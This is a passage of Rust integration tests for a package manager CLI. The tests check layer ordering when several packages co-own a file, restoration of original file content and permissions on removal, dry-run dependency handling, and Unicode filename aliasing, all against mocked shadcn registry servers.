                "name": "wants-rt",
                "type": "registry:ui",
                "dependencies": ["clsx"],
                "files": [{"path": "ui/wants-rt.tsx", "type": "registry:ui", "content": "// WANTS-RT\n"}]
            }),
        ),
        (
            "/r/wants-dev.json",
            json!({
                "name": "wants-dev",
                "type": "registry:ui",
                "devDependencies": ["clsx@^1.0.0"],
                "files": [{"path": "ui/wants-dev.tsx", "type": "registry:ui", "content": "// WANTS-DEV\n"}]
            }),
        ),
        (
            "/r/long-s.json",
            json!({
                "name": "long-s",
                "type": "registry:ui",
                "files": [{"path": "ui/\u{017f}.tsx", "type": "registry:ui", "content": "// LONG-S\n"}]
            }),
        ),
        (
            "/r/ascii-s.json",
            json!({
                "name": "ascii-s",
                "type": "registry:ui",
                "files": [{"path": "ui/s.tsx", "type": "registry:ui", "content": "// ASCII-S\n"}]
            }),
        ),
    ] {
        Mock::given(method("GET"))
            .and(path(route))
            .respond_with(ResponseTemplate::new(200).set_body_json(body))
            .mount(&shadcn_server)
            .await;
    }

    let setup = || {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0","dependencies":{}}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p
    };
    let mp = "src/components/ui/shared.tsx";
    let sha = |body: &str| {
        use sha2::{Digest as _, Sha256};
        format!("sha256-{}", hex::encode(Sha256::digest(body.as_bytes())))
    };
    let backup_rel = |pkg: &str, rel: &str| -> String {
        use sha2::{Digest as _, Sha256};
        let mut h = Sha256::new();
        h.update(pkg.as_bytes());
        h.update(b"\0");
        h.update(rel.as_bytes());
        format!(
            ".lpm/added-source-backups/{}.bak",
            hex::encode(h.finalize())
        )
    };
    let make_ow_mode =
        |p: &TempProject, pkg: &str, bak: &str, inst: &str, layer: Option<u64>, mode: u32| {
            let bak_rel = backup_rel(pkg, mp);
            p.write_file(&bak_rel, bak);
            let mut f = json!({
                "source": "shared.tsx",
                "digest": sha(inst),
                "action": "overwrite",
                "originalDigest": sha(bak),
                "originalMode": mode,
            });
            if let Some(l) = layer {
                f["layer"] = json!(l);
            }
            json!({ "version": "1.0.0", "files": { mp: f } })
        };
    let make_cr = |inst: &str, layer: Option<u64>| {
        let mut f = json!({
            "source": "shared.tsx",
            "digest": sha(inst),
            "action": "create",
        });
        if let Some(l) = layer {
            f["layer"] = json!(l);
        }
        json!({ "version": "1.0.0", "files": { mp: f } })
    };
    let make_shadcn = |mut rec: serde_json::Value, name: &str| {
        rec["source"] = json!({
            "kind": "shadcn",
            "url": format!("{}/r/{name}.json", shadcn_server.uri()),
            "itemDigest": "old",
            "itemName": name
        });
        rec
    };
    let remove_all_top_down = |p: &TempProject| {
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        let mut by_l: Vec<(u64, String)> = st["packages"]
            .as_object()
            .unwrap()
            .iter()
            .map(|(k, v)| (v["files"][mp]["layer"].as_u64().unwrap(), k.clone()))
            .collect();
        by_l.sort_by_key(|a| (std::cmp::Reverse(a.0), a.1.clone()));
        for (_, pkg) in by_l {
            lpm(p).args(["remove", &pkg]).assert().success();
        }
    };

    // 1. Overwrite-rooted stack with tail-reachable shadcn Create co-owner restores
    // original content and 0600 mode after full removal.
    {
        let p = setup();
        p.write_file(mp, "// A\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "p1": make_ow_mode(&p, "p1", "// B\n", "// A\n", None, 0o600),
                    "p2": make_ow_mode(&p, "p2", "// A\n", "// B\n", Some(2), 0o644),
                    "p3": make_ow_mode(&p, "p3", "// B\n", "// A\n", None, 0o644),
                    "@t/sc": make_shadcn(make_cr("// A\n", None), "sc"),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["p1"]["files"][mp]["layer"].as_u64(), Some(1));
        assert_eq!(st["packages"]["p2"]["files"][mp]["layer"].as_u64(), Some(2));
        assert_eq!(st["packages"]["p3"]["files"][mp]["layer"].as_u64(), Some(3));
        assert_eq!(
            st["packages"]["@t/sc"]["files"][mp]["layer"].as_u64(),
            Some(3)
        );
        remove_all_top_down(&p);
        assert_eq!(p.read_file(mp), "// B\n");
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt as _;
            assert_eq!(
                std::fs::metadata(p.path().join(mp))
                    .unwrap()
                    .permissions()
                    .mode()
                    & 0o777,
                0o600
            );
        }
    }

    // 2. Mixed pinned+unlayered 2-hop cycle preserves Layer-1 shadcn Create and
    // deletes the file cleanly when all owners are removed.
    {
        let p = setup();
        p.write_file(mp, "// A\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "@t/a": make_shadcn(make_cr("// A\n", None), "a"),
                    "p2": make_ow_mode(&p, "p2", "// A\n", "// B\n", Some(2), 0o644),
                    "u3": make_ow_mode(&p, "u3", "// B\n", "// C\n", None, 0o644),
                    "u4": make_ow_mode(&p, "u4", "// C\n", "// A\n", None, 0o644),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st["packages"]["@t/a"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(st["packages"]["p2"]["files"][mp]["layer"].as_u64(), Some(2));
        remove_all_top_down(&p);
        assert!(!p.path().join(mp).exists());
    }

    // 3. Shadcn Create co-owner stays attached to its non-tail overwrite when a
    // pinned overwrite returns to ORIG (both unlayered and pinned base).
    for base_layer in [None, Some(1)] {
        let p = setup();
        p.write_file(mp, "// ORIG\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "@t/a": make_shadcn(make_ow_mode(&p, "@t/a", "// ORIG\n", "// V3\n", base_layer, 0o644), "a"),
                    "@t/b": make_shadcn(make_cr("// V3\n", None), "b"),
                    "@t/c": make_shadcn(make_ow_mode(&p, "@t/c", "// V3\n", "// ORIG\n", Some(2), 0o644), "c"),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st["packages"]["@t/a"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(
            st["packages"]["@t/b"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(
            st["packages"]["@t/c"]["files"][mp]["layer"].as_u64(),
            Some(2)
        );
        remove_all_top_down(&p);
        assert_eq!(p.read_file(mp), "// ORIG\n");
    }

    // 4. Consecutive pinned layers never accept wedged self-loops; pure-pinned
    // gaps and Layer-1 non-default-mode self-loops splice cleanly.
    {
        // 4a: Consecutive pinned p1@2, p2@3 with self-loop B->B keeps p1=2, p2=3.
        let p = setup();
        p.write_file(mp, "// B\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "u0": make_ow_mode(&p, "u0", "// U\n", "// A\n", None, 0o644),
                    "p1": make_ow_mode(&p, "p1", "// A\n", "// B\n", Some(2), 0o644),
                    "p2": make_ow_mode(&p, "p2", "// B\n", "// C\n", Some(3), 0o644),
                    "u3": make_ow_mode(&p, "u3", "// C\n", "// B\n", None, 0o644),
                    "loop-b": make_ow_mode(&p, "loop-b", "// B\n", "// B\n", None, 0o644),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["p1"]["files"][mp]["layer"].as_u64(), Some(2));
        assert_eq!(st["packages"]["p2"]["files"][mp]["layer"].as_u64(), Some(3));
        assert_eq!(
            st["packages"]["loop-b"]["files"][mp]["layer"].as_u64(),
            Some(5)
        );

        // 4b: Pure-pinned gap p1@1, p2@3 with self-loop A->A splices loop at layer 2.
        let p_pure = setup();
        p_pure.write_file(mp, "// B\n");
        p_pure.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "p1": make_ow_mode(&p_pure, "p1", "// U\n", "// A\n", Some(1), 0o644),
                    "p2": make_ow_mode(&p_pure, "p2", "// A\n", "// B\n", Some(3), 0o644),
                    "loop-a": make_ow_mode(&p_pure, "loop-a", "// A\n", "// A\n", None, 0o644),
                }
            }))
            .unwrap(),
        );
        lpm(&p_pure)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st_pure: serde_json::Value =
            serde_json::from_str(&p_pure.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st_pure["packages"]["p1"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(
            st_pure["packages"]["loop-a"]["files"][mp]["layer"].as_u64(),
            Some(2)
        );
        assert_eq!(
            st_pure["packages"]["p2"]["files"][mp]["layer"].as_u64(),
            Some(3)
        );

        // 4c: Layer-1 0755 self-loop below p2@2 with tail cycle preserves 0755 at layer 1.
        let p_755 = setup();
        p_755.write_file(mp, "// B\n");
        p_755.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "loop-755": make_ow_mode(&p_755, "loop-755", "// A\n", "// A\n", None, 0o755),
                    "p2": make_ow_mode(&p_755, "p2", "// A\n", "// B\n", Some(2), 0o644),
                    "t1": make_ow_mode(&p_755, "t1", "// B\n", "// A\n", None, 0o644),
                    "t2": make_ow_mode(&p_755, "t2", "// A\n", "// B\n", None, 0o644),
                }
            }))
            .unwrap(),
        );
        lpm(&p_755)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st_755: serde_json::Value =
            serde_json::from_str(&p_755.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st_755["packages"]["loop-755"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(
            st_755["packages"]["p2"]["files"][mp]["layer"].as_u64(),
            Some(2)
        );
        remove_all_top_down(&p_755);
        assert_eq!(p_755.read_file(mp), "// A\n");
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt as _;
            assert_eq!(
                std::fs::metadata(p_755.path().join(mp))
                    .unwrap()
                    .permissions()
                    .mode()
                    & 0o777,
                0o755
            );
        }
    }

    // 5. Dry-run dependency reconciliation honors exclusive ownership, rejects
    // non-object dependency sections, and handles missing package.json cleanly.
    {
        // 5a: Non-exclusive `inserted: true` dep shared with out-of-graph package is
        // NOT yielded in `--dry-run --json` (matches real delivery).
        let p_shared = setup();
        p_shared.write_file(
            "package.json",
            r#"{"name":"app","version":"1.0.0","dependencies":{"clsx":"^2.0.0"},"devDependencies":{"clsx":"^1.0.0"}}"#,
        );
        let mut in_graph = make_shadcn(json!({"version": "old", "files": {}}), "wants-rt");
        in_graph["dependencies"] =
            json!({"clsx": {"spec": "^1.0.0", "section": "devDependencies", "inserted": true}});
        let mut out_graph = make_shadcn(json!({"version": "old", "files": {}}), "other-owner");
        out_graph["dependencies"] =
            json!({"clsx": {"spec": "^1.0.0", "section": "devDependencies", "inserted": true}});
        p_shared.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "@t/wants-rt": in_graph,
                    "@t/other-owner": out_graph,
                }
            }))
            .unwrap(),
        );
        let dry_shared = crate::support::lpm_with_registry(&p_shared, &lpm_mock.url())
            .args([
                "add",
                "@t/wants-rt",
                "--dry-run",
                "--json",
                "--yes",
                "--no-skills",
            ])
            .assert()
            .success()
            .get_output()
            .stdout
            .clone();
        let dry_shared_json: serde_json::Value = serde_json::from_slice(&dry_shared).unwrap();
        assert!(
            dry_shared_json["dependencies_removed"]
                .as_array()
                .is_none_or(Vec::is_empty),
            "non-exclusive inserted dep must not be yielded in dry-run: {dry_shared_json}"
        );

        // 5b: Non-object `devDependencies: []` rejects in dry-run just like real delivery.
        let p_bad_sec = setup();
        p_bad_sec.write_file(
            "package.json",
            r#"{"name":"app","version":"1.0.0","dependencies":{},"devDependencies":[]}"#,
        );
        crate::support::lpm_with_registry(&p_bad_sec, &lpm_mock.url())
            .args(["add", "@t/wants-dev", "--dry-run", "--yes", "--no-skills"])
            .assert()
            .failure();

        // 5c: Missing package.json rejects declared dependencies in dry-run just
        // like real delivery, and succeeds with --no-install-deps.
        let p_no_pkg = setup();
        std::fs::remove_file(p_no_pkg.path().join("package.json")).unwrap();
        crate::support::lpm_with_registry(&p_no_pkg, &lpm_mock.url())
            .args([
                "add",
                "@t/wants-rt",
                "--dry-run",
                "--json",
                "--yes",
                "--no-skills",
            ])
            .assert()
            .failure();
        crate::support::lpm_with_registry(&p_no_pkg, &lpm_mock.url())
            .args([
                "add",
                "@t/wants-rt",
                "--dry-run",
                "--json",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
    }

    // 6. Missing Unicode long-s (`ſ.tsx`) vs ASCII (`s.tsx`) aliases on macOS APFS.
    #[cfg(target_os = "macos")]
    {
        let p_ls = setup();
        if lpm_common::project_git::directory_ignores_case(p_ls.path()) {
            lpm(&p_ls)
                .args([
                    "add",
                    "@t/long-s",
                    "--yes",
                    "--no-install-deps",
                    "--no-skills",
                ])
                .assert()
                .success();
            std::fs::remove_file(p_ls.path().join("src/components/ui/\u{017f}.tsx")).unwrap();
            lpm(&p_ls)
                .args([
                    "add",
                    "@t/ascii-s",
                    "--yes",
                    "--no-install-deps",
                    "--no-skills",
                ])
                .assert()
                .success();
            let st_ls: serde_json::Value =
                serde_json::from_str(&p_ls.read_file("lpm-sources.json")).unwrap();
            let long_s_layer =
                st_ls["packages"]["@t/long-s"]["files"]["src/components/ui/\u{017f}.tsx"]["layer"]
                    .as_u64();
            let ascii_s_layer = st_ls["packages"]["@t/ascii-s"]["files"]["src/components/ui/s.tsx"]
                ["layer"]
                .as_u64();
            assert_eq!(long_s_layer, Some(1));
            assert_eq!(ascii_s_layer, Some(2));
        }
    }
}

#[tokio::test]
async fn backfill_protects_original_mode_pure_pinned_loops_interior_gaps_bom_manifest_and_linear_scale()
 {
    let shadcn_server = MockServer::start().await;
    let lpm_mock = crate::support::mock_registry::MockRegistry::start().await;

    for (route, body) in [
        (
            "/r/top.json",
            json!({
                "name": "top",
                "type": "registry:ui",
                "files": [{"path": "ui/shared.tsx", "type": "registry:ui", "content": "// TOP\n"}]
            }),
        ),
        (
            "/r/top-a.json",
            json!({
                "name": "top-a",
                "type": "registry:ui",
                "files": [{"path": "ui/shared.tsx", "type": "registry:ui", "content": "// A\n"}]
            }),
        ),
        (
            "/r/with-dep.json",
            json!({
                "name": "with-dep",
                "type": "registry:ui",
                "dependencies": ["clsx@^1.0.0"],
                "files": [{"path": "ui/with-dep.tsx", "type": "registry:ui", "content": "// DEP\n"}]
            }),
        ),
    ] {
        Mock::given(method("GET"))
            .and(path(route))
            .respond_with(ResponseTemplate::new(200).set_body_json(body))
            .mount(&shadcn_server)
            .await;
    }

    let setup = || {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0","dependencies":{}}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p
    };
    let mp = "src/components/ui/shared.tsx";
    let sha = |body: &str| {
        use sha2::{Digest as _, Sha256};
        format!("sha256-{}", hex::encode(Sha256::digest(body.as_bytes())))
    };
    let backup_rel = |pkg: &str, rel: &str| -> String {
        use sha2::{Digest as _, Sha256};
        let mut h = Sha256::new();
        h.update(pkg.as_bytes());
        h.update(b"\0");
        h.update(rel.as_bytes());
        format!(
            ".lpm/added-source-backups/{}.bak",
            hex::encode(h.finalize())
        )
    };
    let make_ow_mode =
        |p: &TempProject, pkg: &str, bak: &str, inst: &str, layer: Option<u64>, mode: u32| {
            let bak_rel = backup_rel(pkg, mp);
            p.write_file(&bak_rel, bak);
            let mut f = json!({
                "source": "shared.tsx",
                "digest": sha(inst),
                "action": "overwrite",
                "originalDigest": sha(bak),
                "originalMode": mode,
            });
            if let Some(l) = layer {
                f["layer"] = json!(l);
            }
            json!({ "version": "1.0.0", "files": { mp: f } })
        };
    let make_cr = |inst: &str, layer: Option<u64>| {
        let mut f = json!({
            "source": "shared.tsx",
            "digest": sha(inst),
            "action": "create",
        });
        if let Some(l) = layer {
            f["layer"] = json!(l);
        }
        json!({ "version": "1.0.0", "files": { mp: f } })
    };
    let make_shadcn = |mut rec: serde_json::Value, name: &str| {
        rec["source"] = json!({
            "kind": "shadcn",
            "url": format!("{}/r/{name}.json", shadcn_server.uri()),
            "itemDigest": "old",
            "itemName": name
        });
        rec
    };
    let remove_all_top_down = |p: &TempProject| {
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        let mut by_l: Vec<(u64, String)> = st["packages"]
            .as_object()
            .unwrap()
            .iter()
            .map(|(k, v)| (v["files"][mp]["layer"].as_u64().unwrap(), k.clone()))
            .collect();
        by_l.sort_by_key(|a| (std::cmp::Reverse(a.0), a.1.clone()));
        for (_, pkg) in by_l {
            lpm(p).args(["remove", &pkg]).assert().success();
        }
    };

    // 1a: Pinned Layer-1 native self-same overwrite (0600) + shadcn Create co-owner + L2 overwrite
    // must keep p1 at L1 and restore A at 0600 on full removal.
    {
        let p = setup();
        p.write_file(mp, "// B\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "p1": make_ow_mode(&p, "p1", "// A\n", "// A\n", Some(1), 0o600),
                    "p2": make_ow_mode(&p, "p2", "// A\n", "// B\n", Some(2), 0o644),
                    "@t/co": make_shadcn(make_cr("// A\n", None), "co"),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["p1"]["files"][mp]["layer"].as_u64(), Some(1));
        assert_eq!(
            st["packages"]["@t/co"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(st["packages"]["p2"]["files"][mp]["layer"].as_u64(), Some(2));
        remove_all_top_down(&p);
        assert_eq!(p.read_file(mp), "// A\n");
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt as _;
            assert_eq!(
                std::fs::metadata(p.path().join(mp))
                    .unwrap()
                    .permissions()
                    .mode()
                    & 0o777,
                0o600
            );
        }
    }

    // 1b: Clean native Create(A) + 0600/0755 overwrite u1(A->B) + p2(B->A) reconstructs
    // the zero-broken-link chain nat@1, u1@2, p2@3 and removes the file cleanly on full removal.
    {
        let p = setup();
        p.write_file(mp, "// A\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "u1": make_ow_mode(&p, "u1", "// A\n", "// B\n", None, 0o600),
                    "p2": make_ow_mode(&p, "p2", "// B\n", "// A\n", Some(2), 0o644),
                    "nat": make_cr("// A\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st["packages"]["nat"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(st["packages"]["u1"]["files"][mp]["layer"].as_u64(), Some(2));
        assert_eq!(st["packages"]["p2"]["files"][mp]["layer"].as_u64(), Some(3));
        remove_all_top_down(&p);
        assert!(!p.path().join(mp).exists());
        assert!(!p.path().join("lpm-sources.json").exists());
    }

    // 2: Pure-pinned + Layer-1 self-loop + shadcn co-owner Create evaluates
    // `reserve_bottom_for_create = false`, keeping pinned layers fixed and restoring A.
    {
        let p = setup();
        p.write_file(mp, "// C\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "loop-a": make_ow_mode(&p, "loop-a", "// A\n", "// A\n", None, 0o644),
                    "p2": make_ow_mode(&p, "p2", "// A\n", "// B\n", Some(2), 0o644),
                    "p3": make_ow_mode(&p, "p3", "// B\n", "// A\n", Some(3), 0o644),
                    "@t/co3": make_shadcn(make_cr("// A\n", None), "co3"),
                    "p4": make_ow_mode(&p, "p4", "// A\n", "// C\n", Some(4), 0o644),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["p4"]["files"][mp]["layer"].as_u64(), Some(5));
        assert_eq!(
            st["packages"]["@t/top"]["files"][mp]["layer"].as_u64(),
            Some(6)
        );
        remove_all_top_down(&p);
        assert!(!p.path().join(mp).exists());
    }

    // 3: Constrained interior self-loop claims its unique pinned gap ahead of flexible digest.
    {
        let p = setup();
        p.write_file(mp, "// C\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "p1": make_ow_mode(&p, "p1", "// X\n", "// A\n", Some(1), 0o644),
                    "u2": make_ow_mode(&p, "u2", "// A\n", "// B\n", None, 0o644),
                    "loop-b": make_ow_mode(&p, "loop-b", "// B\n", "// B\n", None, 0o644),
                    "p4": make_ow_mode(&p, "p4", "// B\n", "// A\n", Some(4), 0o644),
                    "loop-a": make_ow_mode(&p, "loop-a", "// A\n", "// A\n", None, 0o644),
                    "p6": make_ow_mode(&p, "p6", "// A\n", "// C\n", Some(6), 0o644),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["p1"]["files"][mp]["layer"].as_u64(), Some(1));
        assert_eq!(st["packages"]["u2"]["files"][mp]["layer"].as_u64(), Some(2));
        assert_eq!(
            st["packages"]["loop-b"]["files"][mp]["layer"].as_u64(),
            Some(3)
        );
        assert_eq!(st["packages"]["p4"]["files"][mp]["layer"].as_u64(), Some(4));
        assert_eq!(
            st["packages"]["loop-a"]["files"][mp]["layer"].as_u64(),
            Some(5)
        );
        assert_eq!(st["packages"]["p6"]["files"][mp]["layer"].as_u64(), Some(6));
    }

    // 4: Post-pinned Create(A) + Overwrite(A->A) does not wedge between consecutive pinned L2/L3.
    {
        let p = setup();
        p.write_file(mp, "// A\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "p1": make_cr("// X\n", Some(1)),
                    "p2": make_ow_mode(&p, "p2", "// X\n", "// A\n", Some(2), 0o644),
                    "p3": make_ow_mode(&p, "p3", "// A\n", "// B\n", Some(3), 0o644),
                    "p4": make_cr("// A\n", None),
                    "p5": make_ow_mode(&p, "p5", "// A\n", "// A\n", None, 0o644),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["p1"]["files"][mp]["layer"].as_u64(), Some(1));
        assert_eq!(st["packages"]["p2"]["files"][mp]["layer"].as_u64(), Some(2));
        assert_eq!(st["packages"]["p3"]["files"][mp]["layer"].as_u64(), Some(3));
        assert_eq!(st["packages"]["p4"]["files"][mp]["layer"].as_u64(), Some(4));
        assert_eq!(st["packages"]["p5"]["files"][mp]["layer"].as_u64(), Some(5));
        assert_eq!(
            st["packages"]["@t/top"]["files"][mp]["layer"].as_u64(),
            Some(6)
        );
    }

    // 5: Unlayered 0600 chain X->A->B with shadcn Create(A) and disk=A stays unbroken.
    {
        let p = setup();
        p.write_file(mp, "// A\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "pkg-1": make_ow_mode(&p, "pkg-1", "// X\n", "// A\n", None, 0o600),
                    "pkg-2": make_ow_mode(&p, "pkg-2", "// A\n", "// B\n", None, 0o644),
                    "@t/co-1": make_shadcn(make_cr("// A\n", None), "co-1"),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st["packages"]["pkg-1"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(
            st["packages"]["pkg-2"]["files"][mp]["layer"].as_u64(),
            Some(2)
        );
        assert_eq!(
            st["packages"]["@t/co-1"]["files"][mp]["layer"].as_u64(),
            Some(3)
        );
    }

    // 6: Mixed slot `s > 0` receives `unlayered_create_digests` so pre-delete branches
    // stay ordered ahead of post-delete recreated branches.
    {
        let p = setup();
        p.write_file(mp, "// D\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "pkg-1": make_ow_mode(&p, "pkg-1", "// X\n", "// A\n", Some(1), 0o644),
                    "pkg-2": make_ow_mode(&p, "pkg-2", "// A\n", "// B\n", None, 0o644),
                    "pkg-3": make_ow_mode(&p, "pkg-3", "// B\n", "// C\n", None, 0o644),
                    "pkg-4": make_cr("// B\n", None),
                    "pkg-5": make_ow_mode(&p, "pkg-5", "// B\n", "// D\n", None, 0o644),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st["packages"]["pkg-4"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(
            st["packages"]["pkg-3"]["files"][mp]["layer"].as_u64(),
            Some(2)
        );
        assert_eq!(
            st["packages"]["pkg-1"]["files"][mp]["layer"].as_u64(),
            Some(3)
        );
        assert_eq!(
            st["packages"]["pkg-2"]["files"][mp]["layer"].as_u64(),
            Some(4)
        );
        assert_eq!(
            st["packages"]["pkg-5"]["files"][mp]["layer"].as_u64(),
            Some(5)
        );
    }

    // 7: Shadcn Create + shadcn self-same overwrite + A->B re-derive cleanly and restore A.
    {
        let p = setup();
        p.write_file(mp, "// B\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "@t/init": make_shadcn(make_cr("// A\n", None), "init"),
                    "@t/same": make_shadcn(make_ow_mode(&p, "@t/same", "// A\n", "// A\n", None, 0o644), "same"),
                    "p3": make_ow_mode(&p, "p3", "// A\n", "// B\n", Some(3), 0o644),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st["packages"]["@t/init"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(
            st["packages"]["@t/same"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(st["packages"]["p3"]["files"][mp]["layer"].as_u64(), Some(2));
        remove_all_top_down(&p);
        assert_eq!(p.read_file(mp), "// A\n");
    }

    // 8: Cycle with 4 self-loops re-derives cleanly into an unbroken chain ending at A.
    {
        let p = setup();
        p.write_file(mp, "// A\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "p1": make_ow_mode(&p, "p1", "// A\n", "// B\n", None, 0o644),
                    "p2": make_ow_mode(&p, "p2", "// B\n", "// C\n", None, 0o644),
                    "l1": make_ow_mode(&p, "l1", "// C\n", "// C\n", None, 0o644),
                    "l2": make_ow_mode(&p, "l2", "// C\n", "// C\n", None, 0o644),
                    "l3": make_ow_mode(&p, "l3", "// C\n", "// C\n", None, 0o644),
                    "l4": make_ow_mode(&p, "l4", "// C\n", "// C\n", None, 0o644),
                    "p7": make_ow_mode(&p, "p7", "// C\n", "// A\n", Some(7), 0o644),
                    "p8": make_ow_mode(&p, "p8", "// A\n", "// B\n", None, 0o644),
                    "p9": make_ow_mode(&p, "p9", "// B\n", "// A\n", None, 0o644),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
